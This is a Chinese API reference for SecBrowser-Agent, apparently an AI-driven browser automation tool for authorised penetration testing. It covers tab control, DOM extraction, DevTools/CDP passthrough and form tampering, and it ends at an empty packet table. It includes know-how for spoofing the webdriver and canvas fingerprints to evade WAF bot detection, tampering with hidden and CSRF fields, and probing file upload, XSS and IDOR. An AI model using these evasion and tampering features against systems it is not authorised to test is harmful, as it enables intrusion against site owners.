# SecBrowser-Agent API 参考

基地址：`http://127.0.0.1:8890/`（HTTP POST）。请求格式：`{"jsonrpc":"2.0","id":1,"method":"方法名","params":{...}}`。WebSocket 端点 `ws://127.0.0.1:8890/ws` **传输层当前不可用**（101 可握手但首帧即 400，托管 HttpListener 无连接劫持，见 known-issues #47，2026-10-15 round4 实测定性）——**调用一律走 HTTP POST**。

> **第九轮（2026-10-14）已实装**：P0-1 store 持久化（`agent.setStorePersistence`/`getStorePersistence`）、P0-2 响应体硬上限（`agent.setResponseLimit`/`getResponseLimit`，默认 2MB，超限 `truncated:true`+`hashScope:"truncated"`）、P0-3 失败探针 FAILED 形态（`BuildFpLine` + `evidence.export` json `failed:true`）、P1-1 `bodyMaxLen:0` 真取全、P1-2 `bodyEncoding:"text"|"base64"` 显式字段（repeater.send/packetDetail）。known-issues #26/#27/#28 已修复。

> **命名约定（避免类推送坑）**：数据包相关方法中，**历史三件套保 `browser.` 前缀**——`browser.packetList` / `browser.packetDetail` / `browser.replay`；**其余数据包操作统一用 `packet.` 前缀**——`packet.search` / `packet.export` / `packet.import` / `packet.diff` / `packet.intercept.*`。旧名 `packet.list` 为**已弃用别名**：仍可调，但 `rpc.methodSchema` 会返回 `deprecated:true` 并提示改用 `browser.packetList`；新代码请直接用 `browser.packetList`。

## 目录

- 版本日志 → [changelog.md](changelog.md)（按时间倒序；契约语义以本文正文为准）

- 状态与浏览器操作
- 抓包与数据包
- 证据指纹与 evidence.export（E4 台账）
- 拦截与改包
- 匹配替换 Match & Replace
- Cookie 与 Web 存储
- 会话导出/导入/CSRF
- 重放器
- 模糊测试 / Intruder（载荷位 + 字典循环）
- 宏 / 动态令牌关联（Macro）
- 序列编排 sequence.run
- 编解码 Codec（Base64 / URL / Hex / JWT）
- WebSocket 捕获分析
- 外带 / OOB（盲 SSRF、盲 XSS、SSRF 回调）
- 越权 IDOR/BOLA 扩展到 N 角色
- 限流自动探测
- 业务不变量断言
- Webhook 回调模拟器
- 上游代理链式转发 + TLS
- 越权 IDOR/BOLA 助手
- 会话处理 / 自动重认证
- 网站源码
- 侦察 / 技术栈指纹（recon）
- Agent 控制
- 逻辑漏洞测试助手（表单参数篡改/文件上传/竞态）
- 错误处理
- PowerShell 封装示例
- 已知边界（尚未内置，按需取舍）
- 已知限制与绕过
- 能力索引（白盒/竞态/播种/WS/盲注/GraphQL/handoff）
- Token 节流（增强）

## 状态与浏览器操作

> **标签模型与 `tabId` 作用域约定**：每个标签是独立的 CEF 浏览器上下文（Cookie/存储/缓存天然隔离），用稳定 `id` 寻址（**不要用 `index`**，它会随关闭/重排变化）。下列 `browser.*` / `cookie.*` / `storage.*` / `session.*` / `browser.packetList` / `browser.packetDetail` / `ws.enable` / `recon.fingerprint` 均接受**可选 `tabId`**：传 `tabId` 时临时把该标签设为本次调用的作用域、调用结束恢复原来的激活标签；**不传 `tabId` 行为完全不变**（作用于当前激活标签）。AI 批量/连续操作标签前，先 `browser.listTabs` 取当前 id 集合，再逐 `id` 操作，禁止依赖上次的 index。关闭/批量关闭仅允许关闭本会话创建或接管的标签，归属不明返回 `PERMISSION` 错误；标签不存在返回 `TAB_NOT_FOUND`。

| 方法 | params | 返回 |
|---|---|---|
| `agent.status` | `{}` | state、onLoginPage、currentUrl、packetCount、interceptEnabled、heldIntercepts、**evidenceCount（reqId 上限）**、**evalAwaitPromise**、**throttle={enabled,currentStrategy,baseMs,maxMs,perHost,maxRetries,perHostState,probeWindows}**、**headless（true=--headless windowless 启动，无窗口；截图不可用）**、**pageDead（P5：仅 currentUrl=chrome-error:// 时出现 true，恢复导航后自然消失；正常态无此键）** |
| `agent.fingerprint` | `{"tabId":"可选标签id"}` | **指纹健康**：`{ok,tabId,webdriver,tlsJa3:null,headlessLikelihood:"high\|mid\|low",canvasRandomized,stealth,plugins,ua,limitations}`；likelihood 判据=webdriver 或 UA 含 HeadlessChrome→high，非 stealth 且 plugins==0→mid，否则 low（CEF 默认实测 webdriver=false/plugins=5/low）；`tlsJa3` 恒 null（JA3/HTTP2/WebGL 指纹 CEF 内不可仿真，见 known-issues）；`canvasRandomized`=stealth 注入的 2D canvas 扰动是否生效 |
| `browser.navigate` | `{"url":"...","timeoutMs":8000,"waitUntil":"domcontentloaded","tabId":"可选标签id","stealth":false}` | `{ok,url,state,title,finalUrl,requestedHost,finalHost,redirectedCrossHost,onLoginPage,hint}`；state ∈ complete/timeout/failed；缺 `://` 自动补 https；带 scheme（`data:`/`about:` 等）不再误补前缀；（续见本节末尾条目） |
| `browser.navigateAndCapture` | `{"url":"...","filter":"可选，同 packetList 语义","waitMs":800,"maxPackets":20,"timeoutMs":可选,"tabId":"可选"}` | **组合动作**：导航完成后静默捕获 `waitMs`（默认 800ms，给 XHR/JSONP 留时间），返回 `{ok,finalUrl,state,title,matched:{count,packets:[{id,method,url,status,reqLen,respLen}]}}`——只回**命中包摘要**，要详情再单跳 `packetDetail {id}`；（续见本节末尾条目） |
| `browser.domSearch` | `{"keyword":"formhash"}` 或 `{"regex":"name=\\w*","maxHits":10,"contextLen":120,"root":"#login","tabId":"可选"}` | **DOM 先搜后读**：`keyword` 与 `regex` **二选一**（keyword 大小写不敏感、regex 先校验语法），搜 `outerHTML`（含标签属性），返回 `{url,title,count,hits:[{snippet,context}],truncated}`；`snippet`=命中文本（≤200 字符），`context`=窗口（默认 120 字符、空白折叠）；命中 0 回 `count:0`；（续见本节末尾条目） |
| `browser.getDom` | `{}` 或 `{"root":"#login","pick":["inputs"],"textMaxLen":20000,"tabId":"可选标签id"}` | `{url,title,text,inputs[],links[],activeElement}`；input 带 recommendedSelector；文本默认截 2 万字；`tabId` 指定作用域标签 |
| `browser.extract` | `{"selector":".item","attr":"text|href|可选属性名","tabId":"可选标签id"}` | **CSS 选择器结构化提取**：从页面按选择器取字段，返回 `{ok,count,items[]}`（`attr` 省略取 text，`attr:"href"` 取属性值）；只回命中字段不回整段 DOM，省 token |
| `browser.extractParams` | `{"scope":"forms\|dom\|url\|all(默认)","idPattern":"可选正则","tabId":"可选标签id"}` | **参数提炼**：一次枚举表单隐藏字段/输入框/URL query/路径 ID，返回 `{ok,scope,count,params[]}`（**wrapper 非裸数组，偏离建议签名**）；params 项 `{name,value,type:"hidden\|input\|query\|path",suspiciousId,idKind?}`——suspiciousId=ID 词表命中（camel/下划线/数字切词+33 词）或 value 为 ≥4 位纯整数/UUID；（续见本节末尾条目） |
| `browser.extractEndpoints` | `{"filter":"可选，同 packetList 语义","includeStatic":false,"minReq":1,"tabId":"可选"}` | **SPA 端点提炼（P9）**：聚合当前/过滤后的 XHR/fetch 包流 → 去重 + 路径模板化（≥4 位纯数段/UUID 段→`{id}`，版本号 v3 保留）+ 参数抽取，返回 `{ok,count,endpoints[]}`；（续见本节末尾条目） |
| `browser.screenshot` | `{}` / `{"tabId":"可选标签id"}` / `{"chrome":false}` / `{"clip":{"x":0,"y":0,"width":800,"height":300,"scale":1}}` / `{"fullPage":true}` / `{"selector":"#x"}` / `{"chrome":true}` / `{"withDevTools":true}` | 截取当前页面 PNG，**默认纯页面**（`chrome:false` 缺省）；返回 `{ok,format:"png",data,savedPath,url,stripped,fullPage,mode,chrome}`，base64 默认剥离（`data:null`+`savedPath` 落盘）。✅ `selector` 已修复（`mode:"selector"`）；（续见本节末尾条目） |
| `browser.openDevTools` | `{}` / `{"tabId":"可选标签id"}` / `{"side":"right","width":480}` / `{"side":"bottom"}` / `{"ratio":0.4}` | 打开当前（或指定 `tabId`）标签的 **Chrome DevTools 面板，停靠页面右侧（`side:"right"`）或底部（`side:"bottom"`）**，不再弹独立窗口；`ratio`（0.1–0.9 面板占比）与 `width`（px）**二选一，同传 → `PARAM_CONFLICT`**；**无参调用恢复上次的 side/ratio/activePanel（P2 记忆）**；（续见本节末尾条目） |
| `browser.devtools.close` | `{}` / `{"tabId":"可选标签id"}` | 关闭 DevTools 面板：`CloseDevTools()` + 隐藏 `DevToolsPanel`；返回 `{ok,tabId}`。**记忆保留（P2）**：只翻 `docked:false`，ratio/side/activePanel 存入 `_dtStates`，下次**无参 `openDevTools` 原样恢复**（含面板视图） |
| `browser.devtools.selectTab` | `{"panel":"network"}` / `{"panel":"sources","tabId":"可选"}` | **切换 DevTools 面板视图（P0）**：`panel` ∈ `elements\|console\|network\|sources\|application\|performance\|memory\|security\|lighthouse\|recorder`（超出→`INVALID_PANEL`）；（续见本节末尾条目） |
| `browser.devtools.getState` | `{}` / `{"tabId":"可选"}` | 查询 DevTools dock 状态：返回 `{ok,docked,side,ratio,activePanel,tabId}`，**并带回读字段** `networkPanelAvailable`（bool）、`panelTabs`（主面板清单）、`selectedRequest`（选中请求 URL）、`activeDetailTab`（当前详情子标签）。**`activePanel` 从面板 DOM 回读真实选中态**（`.tabbed-pane-header-tab.selected` 文本），不以缓存为准——曾因缓存导致 UI 已切但状态仍报旧值。close 后仍可读记忆值 |
| `browser.devtools.resize` | `{"ratio":0.4,"side":"可选 right/bottom","tabId":"可选"}` | 调节 DevTools 面板与页面的占比：`ratio` 0.1–0.9（面板占窗口比，必填），`side` 不传保持当前方向；返回 `{ok,ratio,side,activePanel,tabId}`；面板未开/close 后→结构化 `DEVTOOLS_NOT_DOCKED`（不再抛 RPC 异常） |
| `browser.devtools.send` | `{"method":"<CDP方法>","params":{...},"tabId?","sessionId?"}` | **通用 CDP 透传**：`ExecuteDevToolsMethodAsync(method, params)`，覆盖 DevTools 全功能（Elements→`DOM.*` / Console→`Runtime.*` / Network→`Network.*` / Sources→`Debugger.*` / Application→`Storage.*` 等）；返回 `{ok,method,messageId,result:<CDP响应JSON字符串>,tabId}`。（续见本节末尾条目） |
| `browser.devtools.selectRequest` | `{"match":{"index":0}}` / `{"match":{"url":"s.js"}}` / `{"match":{"method":"GET"}}` / `{"timeoutMs":4000}` | **选中 Network 面板内某条请求并打开详情区**：`match` 三选一（`index` 列表序号 / `url` 请求名子串 / `method` HTTP 方法）；成功后 DOM 回读确认详情子标签已出现才算成功（**杜绝假成功**）。（续见本节末尾条目） |
| `browser.devtools.selectDetailTab` | `{"name":"Preview"}` | **切换已展开请求详情的子标签**：`name` ∈ `Headers`/`Payload`/`Preview`/`Response`/`Initiator`/`Timing`（大小写不敏感，可 `preview` 简写）；fire 后回读选中态才算成功。强命中 `via:ok:doc:id:detail-tab:<Name>`；同步刷新 `getState.activeDetailTab`。失败码：`DETAIL_TAB_UNKNOWN`（拼写错）/ `NO_REQUEST_SELECTED`（未选中请求）/ `DETAIL_TAB_UNAVAILABLE`（该响应类型无此标签，如图片无 Preview） |
| `browser.devtools.subscribe` | `{"domains":["Runtime","Console","Network",...],"tabId?"}` | 订阅 DevTools 域事件（catch-all handler + 域前缀过滤 + `<domain>.enable`）；返回 `{ok,subscribed,tabId}`。✅ 实测：订阅后导航/执行 JS，`browser.devtools.events` 稳定返回 `Network.requestWillBeSent`/`responseReceived`/`Runtime.consoleAPICalled`/`Console.messageAdded` 等事件 |
| `browser.devtools.events` | `{"tabId?","since?","limit?"}` | 拉取已订阅事件队列（每 tab 上限 5000 条，自动清理）；返回 `{ok,events,count,nextSince,tabId}`。✅ 实测随订阅产生非空事件流（`count>0`） |
| `browser.click` | `{"selector":"#submit"}` | `{selector,ok,result,error}` |
| `browser.fill` | `{"selector":"#user","value":"admin","type":"text","name":"username"}` | `{selector,ok,result,error}`；超 maxlength 返回 TRUNCATED 警告。**`value` 支持数组**：`#user` 类文本填字符串；**级联/下拉选择器填路径数组**（如 Ant Cascader `["一级","二级","三级"]`，逐级一项），或单选/下拉的 `[首选,备选]`。picker 未识别时可加 `fallbackText:true` 回退文本填写。⚠️ 级联**多级必须给完整路径**（二级级联只给 `"河北"` 会失败，须 `["河北","石家庄"]`）。✅ 失败路径也会关面板，**不再毒化后续调用**，无需 refresh 救援 |
| `browser.eval` | `{"script":"JS 代码","scriptFile":"可选本地绝对路径（与 script 二选一）","awaitPromise":false}` | 在当前页面执行 JS。**scriptFile（P3）**：服务端直接读文件内容作脚本执行，彻底绕开 JSON 转义（正则 `\s`/双引号零转义）；（续见本节末尾条目） |
| `browser.back` | `{"tabId":"可选标签id"}` | `{ok:true}`；指定标签后退（不传=激活标签） |
| `browser.forward` | `{"tabId":"可选标签id"}` | `{ok:true}`；指定标签前进 |
| `browser.refresh` | `{"tabId":"可选标签id"}` | `{ok:true}`；指定标签重新加载 |
| `browser.newTab` | `{"url":"可选初始 URL","active":true,"inGroup":"可选组名","title":"可选AI标注","cloneSessionFrom":"可选tabId","waitUntil":"domcontentloaded"}` | `{ok,id,url,title,active,groupId?}`；新建标签。`active:false`=后台新建不抢焦点；`cloneSessionFrom`=复制该标签会话开新标签（IDOR 双账号基线）；`title`=AI 手动打业务标签 |
| `browser.switchTab` | `{"id":"t2"}` 或 `{"toNext":true}`/`{"toPrev":true}`/`{"byTitleContains":"home"}`/`{"byUrlContains":"admin"}` | `{ok,id,url,title}`；切换激活标签（便利参数内部先 listTabs 解析成 id） |
| `browser.listTabs` | `{}` 或 `{"groupId":"可选过滤某组"}` | `{activeId,count,tabs:[{id,title,url,active,pinned,muted,groupId,loading}]}`；轻量摘要（不回 cookie/包数，富数据用 getTabInfo） |
| `browser.closeTab` | `{"id":"t3"}` 或 `{"byUrlContains":"logout"}` | `{ok,id,closed:true}`；关闭单个标签（归属不明返回 `PERMISSION`） |
| `browser.closeTabs` | `{"mode":"others|right|left|all|duplicates","exceptId":"可选","keepPinned":true}` | `{ok,closedIds:[],remaining}`；批量关闭；`duplicates`=关 URL 重复；`keepPinned`=跳过固定标签 |
| `browser.duplicateTab` | `{"id":"t1","active":false}` | `{ok,id,sourceId,url,title}`；复制标签（同 URL 新 id） |
| `browser.reopenTab` | `{"index":0}` | `{ok,id,url,title}` 或 `NO_RECENT_TAB`；撤销关闭（0=最近关闭） |
| `browser.pinTab` / `browser.unpinTab` | `{"id":"t2"}` | `{ok,id,pinned}`；固定/取消固定 |
| `browser.muteTab` | `{"id":"t3","muted":true}` | `{ok,id,muted}`；静音/取消静音 |
| `browser.moveTab` | `{"id":"t3","toIndex":0}` 或 `{"toGroup":"g1"}` | `{ok,id,index}`；重排顺序或改组 |
| `browser.setTabTitle` | `{"id":"t2","title":"A-account(admin)"}` | `{ok,id,title}`；AI 手动标注标题，防多账号混 |
| `browser.getTabInfo` | `{"id":"t2"}` | `{ok,id,title,url,active,pinned,muted,groupId,loading,status,favicon,cookieCount,packetCount,loginState,sessionName,createdAt,screenshotPath}`；富元数据，决定 reauth 前一次取 `loginState` 替代多轮探针 |
| `browser.findTab` | `{"keyword":"report","scope":"title|url|both(默认)"}` | `{ok,count,matches:[{id,title,url}]}`；多标签秒搜定位 |
| `browser.groupTabs` | `{"ids":["t2","t3"],"groupName":"IDOR-AB","groupColor":"blue(可选)"}` | `{ok,groupId,ids}`；建组 |
| `browser.ungroupTab` | `{"id":"t3"}` | `{ok,id,groupId:null}`；移出组 |
| `browser.listGroups` | `{}` | `{ok,groups:[{groupId,name,color,tabIds:[]}]}`；列组 |
| `browser.tileTabs` | `{"ids":["t2","t3"],"layout":"horizontal|vertical|grid","capture":true}` | `{ok,layout,tabs:[{id,url}],screenshotPath?}`；渲染层把指定标签并排平铺（不破坏用户当前视图），`capture:true` 合成对比图落盘（不回 base64），IDOR A/B 直接进 sec-report 证据 |
| `browser.uploadFile` | `{"selector":"#up","filePath":"C:/a.png"}` 或 `{"selector":"#up","filePaths":["a.png","b.jpg"]}` | 通过 CDP `DOM.setFileInputFiles` 设置 `<input type=file>`（测试文件上传/任意文件上传漏洞），无需用户点击，返回 `{ok,selector,files}`。也适用于**页面交互后才动态出现**的 `<input type=file>`（先触发其出现，再赋值）；判成功要回读该控件所属 UI 是否真的消费了文件。具体业务表单的填写 SOP（如漏洞盒子提交页的编辑器插图）见 `vulbox-report` skill |
| `browser.select` | `{"selector":"#role","value":"admin"}` | 设置 `<select>` 选中项并触发 input/change，返回 `{selector,value,result}`；不匹配选项值返回 `VALUE_NOT_MATCHED`。**`value` 支持数组**（Cascader 多级路径），自动分流 Cascader/AntSelect/自定义 picker。（续见本节末尾条目） |
| `browser.pick` | `{"selector":"#cascader1","value":"二级"}` 或 `{"selector":"...","value":["一级","二级","三级"],"fallbackText":false}` | 显式"请选择"型 picker / Cascader 填写入口，返回 `{selector,ok,picked,result,warn}`；`result` 为 `FILLED` 或具体原因（`NOT_A_PICKER` / `CASCADER_COLUMN_NOT_MATCHED` / `CASCADER_PANEL_NOT_OPEN` / `PICKER_NOT_COMMITTED` 等）。**只有真正提交成功才 `ok:true`**（防假成功）。（续见本节末尾条目） |
| `browser.check` | `{"selector":"#agree","checked":true}` | 勾选/取消 **checkbox**，返回 `{selector,ok,result:"CHECKED:true",isChecked}`（幂等：已勾选再调不翻转；双向可切）。✅ v8 起：`result` 统一**小写** `CHECKED:true`；**打单选也可用**（内联实现、尊重 `checked` 语义）——`{ok:true,result:"CHECKED:true",isChecked:true}` 两字段一致；`checked:false` 打已选中返回 `RADIO_CANNOT_UNCHECK`，打 `disabled` 返回 `RADIO_DISABLED` 且不污染 DOM（单选仍推荐语义更明确的 `browser.radio`） |
| `browser.radio` | `{"selector":"input.ant-radio-input[value=\"1\"]","value":"1"}` | 设置 Ant Radio 单选，返回 `{selector,ok,result,isChecked,verified}`（`result=RADIO_SET`）。**禁用项直接返回 `ok:false / RADIO_DISABLED` 且不置位**（避免同组双 checked 脏 DOM） |
| `browser.setAttribute` | `{"selector":"input[name=csrf]","name":"value","value":"篡改值"}` | 篡改元素属性；`name=value` 同时改写属性与 property，`name=disabled`/`readonly` 同步清 property，用于改隐藏字段/绕过前端校验，返回 `{selector,name,value,result}` |
| `browser.submit` | `{"selector":"#form 可选"}` | 提交表单（优先 `requestSubmit()`，否则 `submit()`）；不传 selector 时提交当前焦点首表单，返回 `{selector,ok,result,warning,error}` |
| `browser.getAttributes` | `{"selector":"#csrf"}` | 读取元素 `tag/type/全部 attributes/value/checked/text/name/id`，用于读取隐藏 token 等，返回 `{tag,type,attributes,value,checked,text,name,id}` |
| `browser.renderHtml` | `{"html":"<h1>PoC</h1>"}` 或 `{"packetId":3}` | 把 HTML/响应体渲染成页面（data: URL 预览），用于验证存储型 HTML/XSS PoC，返回 `{ok,url}` |
| `browser.waitForSelector` | `{"selector":"#x","timeoutMs":5000,"visible":false}` | 轮询直到元素出现（visible=true 还要求可见），返回 `{found,elapsedMs,selector}` |
| `browser.waitForNetworkIdle` | `{"idleMs":500,"timeoutMs":15000}` | 等网络空闲（idleMs 内无在途请求），返回 `{idle,waitedMs,requests}`；SPA 等异步加载后断言用 |

### 上表方法说明（长文，按需阅读）

- `browser.navigate` —— `tabId` 指定作用域标签，不传则作用于激活标签。加载前先 DNS+TCP 预检（v4/v6 轮换、最多 3 次连接、500ms 间隔、单次 1.5s 超时），失败**不发起导航**并返回结构化错误——`dns_fail`→`TARGET_UNREACHABLE`（`data.diagnostics.verdict=dns_fail`、`dnsResolved:false`、消息含"DNS 解析失败"）；连接被拒→`TARGET_UNREACHABLE`（verdict=refused，不可重试）；
  全部超时→`TARGET_TIMEOUT`（**`data.deprecatedCode:"TARGET_UNREACHABLE"`** 兼容旧判读，verdict=transient_failure，应重试）；`data.diagnostics` 含 `{verdict,dnsResolved,dnsCname,attempts:[{n,family,ms,ok:true}|{n,family,ms,err}]}`。预检通过后加载仍可能 `state:timeout`（正常语义）。跨域重定向（`redirectedCrossHost:true`）且未检出登录页时 `hint` 提示登录态失效/风控风险。LoadUrl 后先等 
  IsLoading 置位或 URL 变化（≤1s）再判 complete，不再读到上一页 URL（回归测试 T7-28）。**限流退避**：`agent.setThrottle enabled` 时，导航响应 429/503/带 Retry-After 自动退避重试（最多 3 次），返回增 `throttled/retries/waitedMs`。**stealth**：`stealth:true` 对该标签一次性注册 `Page.addScriptToEvaluateOnNewDocument`（navigator.webdriver=false + chrome.runtime 兜底 + 2D canvas 
  getImageData/toDataURL 克隆扰动，幂等）；**关闭开关**：显式 `stealth:false` 导航时先撤销该标签注册并刷新，本次导航起回 native；`agent.stealth.reset` 可随时显式撤销当前标签（见 Agent 控制）；导航到 WAF 挑战页且 `agent.fingerprint` 判 headlessLikelihood=high 时 `hint` 指引 `stealth:true`/sendInPage 换通道。**死页检测（P5）**：导航返回前检测最终页面态——`finalUrl`/实际 URL 为 
  `chrome-error://`、`chrome://`（非用户主动请求）、`about:blank`（非请求目标），或 title 为空且 body 文本长度为 0 时，响应增 `pageDead:true` + `warning:"页面加载失败或已崩溃（chrome-error），建议改用 networkidle 重试或检查网络/证书"`；`ok`/`state` 语义不变（网络层导航确实完成时仍 ok:true），**正常页面不出现这两个键**
- `browser.navigateAndCapture` —— 消"导航→抓包→定位→详情"四跳链。`filter`/`maxPackets`(1..100) 缺省不筛/20；`newPacketCount`（本次窗口按 filter 命中的新增包数，=matched.count，便于不展开 matched 直读）与 `redirectedCrossHost`（最终落点 host ≠ 请求 host，配合登录态判断）；navigate 判死（pageDead）时透传 `pageDead`/`warning`，正常页面不出现（P5）
- `browser.domSearch` —— `maxHits` clamp 1..50、`contextLen` clamp 16..1000；`root` 限定子树（不命中回 `rootMissing:true`）；返回体通常 <2KB，可完全替代"拉 2 万字符 getDom 再 find"；与 `assert.check` 衔接
- `browser.extractParams` —— `idPattern` 覆盖词表但数值启发保留；非法正则/scope 报错。**P8**：suspiciousId=true 项附 `suggestedCompare:[{type,endpoint,confidence}]` 启发建议（纯启发需人工复核，非 suspicious 项不出现该键）——路径父段命中 `/user\|/member\|/account\|/profile` 等资源词→`type:self`（`/me` 本人基线）+`type:list`（`/s/list` 同类列表对照）**high** 置信；
  query/表单 id→`type:self`+`type:ab`（同端点参数值换 `<otherId>` 的 A/B 模板）**low** 置信（页面路径本身是资源级时升 high）。与 `recon.fingerprint` 互补（被动证据链 vs 参数篡改前的"疑似 ID 参数"枚举）
- `browser.extractEndpoints` —— endpoints 项 `{method,templateUrl,params[],sampleReqId,sampleReqHash,occurrences}`——`sampleReqId`/`sampleReqHash` 关联真实包（可回 `packetDetail` 取证、可重放，不脱离证据链）；
  params 项 `{name,in:"query\|path\|body",sample,suspiciousId}`，命中词表/数值启发时附 `suggestedCompare`（路径 `{id}` 型 `self`(样本实 URL)+`ab`(`<otherId>` 模板) **high**；query/body 型 **low**），与 extractParams/P8 同一词表口径；`includeStatic:false`（默认）排除 Script/静态资源（`.js/.css/.png` 等）；`minReq` 过滤低频端点（默认 1）；
  提炼结果直接喂假设通道 A。test_server `/api/spa` 为验收靶页
- `browser.screenshot` —— ✅ `chrome:true` 已实现（`mode:"window"`，返回含地址栏/侧栏外壳的整窗图，需地址栏证据时用） ; `withDevTools:true` 页面+DevTools dock 面板合成截图（**只含网页渲染面 + DevTools 面板，无 secbrowser 外壳 UI**；遮挡/最小化可截；未 dock→`DEVTOOLS_NOT_DOCKED`，与 chrome/fullPage 互斥→`PARAM_CONFLICT`；
  真空白帧→`DEVTOOLS_CAPTURE_BLANK`——**空白判定按图像是否退化（唯一色数/熵/方差），不是颜色够不够花**，已修过把 985 色正常面板图误判空白的缺陷；**任何异常不再抛笼统 -32603**→结构化 `PAGE_CAPTURE_ERROR`/`DEVTOOLS_CAPTURE_ERROR`（hint 带异常消息）；
  返回追加 `devtools:{docked,side,panel,composite}`，附 `debug:{pageSrc,panelSrc,dsf,canvas,panelCtl,viewportExp,requestRect,detailRect,previewRect}` 九键自校验（**rect 只在选中请求且详情子标签已切时非 null**：先 `selectRequest`→`selectDetailTab`→再截图；复合左上原点、像素、已含 dsf）；
  **headless（--headless OSR）模式不支持截图**→返回 `ok:false`、`code:"SCREENSHOT_HEADLESS_UNSUPPORTED"`、`data:null`（无 RenderHandler 画面，禁空图假成功），改用 `browser.getDom`/`browser.devtools.*`/`browser.domSearch` 取页面证据
- `browser.openDevTools` —— 返回 `{ok,mode:"docked",side,ratio,activePanel,tabId,url}`；Show 后 sanity 校验（panel.Visible+Controls>0）不通过→`DEVTOOLS_OPEN_FAILED`。面板含 Elements/Console/Network/Sources/Application 全套；合规：仅授权靶机使用
- `browser.devtools.selectTab` —— 对 `devtools://` 前端 `Runtime.evaluate`（async 表达式 + awaitPromise）：`#tab-{panel}` id 精确命中 → **fire 后回读 `aria-selected`/`selected` 才算成功（杜绝假成功）**；id 缺失时 `aria-label`/文本兜底（`qtab`，application 面板 `UI.panels` 注册键为 resources）；窄面板自动"临时调宽 0.85→切→还原"（ratio<0.7）；
  溢出 tab 走 `»` 溢出菜单（评分定位排除 main-menu → 点击 → await 渲染 → 菜单项中文文本命中 → 回读，全程约 650ms）；多 devtools target 时**倒序新 target 优先**（close 后僵尸 target 防护）。返回 `{ok,activePanel,via,tabId}`（`via` 必为强命中：`ok:doc:id:network\|sel=true` 或 `ok:menu:zh:*\|sel=true`，**禁止 walk-leaf/文本弱命中**）。失败**必带 `error.code`**：非法 panel→`INVALID_PANEL`；
  未 dock→`DEVTOOLS_NOT_DOCKED`；id 全无→`PANEL_NOT_FOUND`（hint=`miss:no-id:*`）；fire 后未选中→`PANEL_SWITCH_FAILED`（hint 带 `opened:*|ov=<按钮>|idq=<元素数>|menus=<可见菜单项>` 前端诊断）；内部异常→`INTERNAL_ERROR`；与 `browser.screenshot {withDevTools:true}` 配合可目检
- `browser.devtools.send` —— ✅ 实测 `DOM.getDocument`（拿到 root 节点）、`Runtime.evaluate("1+1")` 返回 `value:2` 正常。⚠️ **`result` 是 JSON 字符串，需要二次 `JSON.parse(result)` 才能取字段**（双层编码，勿直接 `.value`）；⚠️ **`Debugger.enable` 会暂停/接管调试，用完必须配对 `Debugger.disable`**，否则可能影响后续导航与断点；
  `Runtime.evaluate` 的 `awaitPromise`/`returnByValue` 按需带参。✅ **`sessionId` 透传已打通**：传 sessionId 时命令发往该 CDP 会话（对照铁证：带 sessionId 的 `Runtime.evaluate location.href` 返 `devtools://devtools/bundled/devtools_app.html?...`，不带则返页面 URL）。会话获取：`Target.getTargets`（**result 是字符串且内层又含 result 字段，
  需连解两次 `json.loads`**）→ `Target.attachToTarget{targetId,flatten:true}` → 取 `sessionId`。这是操作面板内部 DOM 的唯一通道
- `browser.devtools.selectRequest` —— 返回 `{ok,via,selected:{index,url,method,status,name,detailTabs[]},panelSwitched?,previousPanel?}`；强命中 `via:ok:doc:id:network-details-view`。面板不在 Network 时**自动切入**并回显 `panelSwitched:true`+`previousPanel`（副作用可观测）。失败码：`REQUEST_ROW_NOT_FOUND`（匹配不到）/ `INVALID_MATCH`（空 match）/ 
  `PANEL_UNAVAILABLE`。⚠️ `url` 匹配当前只对 name 列生效，需完整 URL 子串匹配时先用 `index` 定位。点击后详情区未展开 → `DETAIL_NOT_OPENED`（同样不报假成功）
- `browser.eval` —— 与 `script` 同给→`PARAM_CONFLICT`，文件缺失→`SCRIPT_FILE_NOT_FOUND`，两个都缺→`PARAM_MISSING`（均 `-32602`）。**语义化（CDP 主路径）**：返回 `{ok,result,undefined,promise,error,code,line,column,hint}`——`result` 为返回值 JSON 字符串；**`undefined:true`** 区别于 JSON `null`（result 同为 null，hint 标注）；
  **裸 Promise**（不 await）→`promise:true`+result:null+hint（不再静默序列化成 `{}`/null）；**JSON 解析失败**（HTTP 层非法 JSON，如 `\s`/`"` 未转义）→ `-32700`+`error.data.code:"JSON_PARSE"`（回显出错位置±40 字符 `context`（`▶X◀` 标记）+ `suspects` 疑似未转义正则元/引号 + tip，不再是裸 invalid escapable character）；
  **语法错误**→`ok:false`+`code:"EVAL_SYNTAX"`+`line`/`column`（1 基）+`error`；**`awaitPromise:true`** 等待兑现取值，15s 未兑现**或挂起 Promise 被 GC（CDP "Promise was collected"）**→`code:"EVAL_TIMEOUT"`；兑现值为对象时经 callFunctionOn 按需序列化（不重跑表达式）；运行时异常→`EVAL_ERROR`（error 含描述+堆栈行）；
  CDP 通道不可用且 `awaitPromise:true`→抛错 `EVAL_PROMISE_UNSUPPORTED`（hint 建议同步化写法），否则回退 CEF 旧路径（仅同步脚本）；`agent.status` 可见 `evalAwaitPromise:true`
- `browser.select` —— ✅ v8 起**已预选值的 AntSelect 再调走幂等**：`{ok:true,result:"FILLED",actual:<当前选中值>}`（不再报 `OPTION_NOT_FOUND`）；失败报错回传**真实选项文本** `OPTION_NOT_FOUND options=[…]`（不再是 `candidates=N`）。✅ v9 起两处已修：① **远程搜索型**（`input.ant-select-search__field`，
  容器有 id、input 无 id）**冷启动单次调用即可**——内部先打关键字触发异步加载、轮询到选项再选（实测容器 id 选择器一次调用即 `ok:true/FILLED`，多命中取最优）；② **候选与失败扫描已限定在本控件的下拉内**（`aria-owns` → 唯一可见 `.ant-select-dropdown`），把**左侧导航项文本当候选值传入也不会误点** `.ant-menu-item`（实测 URL 不变、只报本控件下拉为空）。⚠️ 注意：关键字过短（1 字）远程可能返回空 → `OPTION_NOT_FOUND options=[（下拉为空）]`，给 2 字以上更稳；
  若同时有别的下拉开着（可见 `.ant-select-dropdown` 数量 ≠ 1），会保守判为解析不到下拉而报 `（下拉为空）`（不会瞎点，但错误码不是 `DROPDOWN_AMBIGUOUS`）
- `browser.pick` —— ✅ v6 起**级联失败不再毒化后续**：失败路径也会关面板（失败后 `["none"]`），双面板同开 `["block","block"]` 也能自愈（实调用仍 `ok:true/FILLED`），无需 refresh 救援。⚠️ 报错里的 `available`（级联）在 v5+ 已能返回**本控件该级**真实项；v9 起 AntSelect 的 `OPTION_NOT_FOUND options=[…]` 也**已限定在本控件下拉内**（实测：另一个控件的下拉可见时，对目标控件填空命中值只会报 `（下拉为空）`，不串到别的控件选项）

## 抓包与数据包

| 方法 | params | 返回 |
|---|---|---|
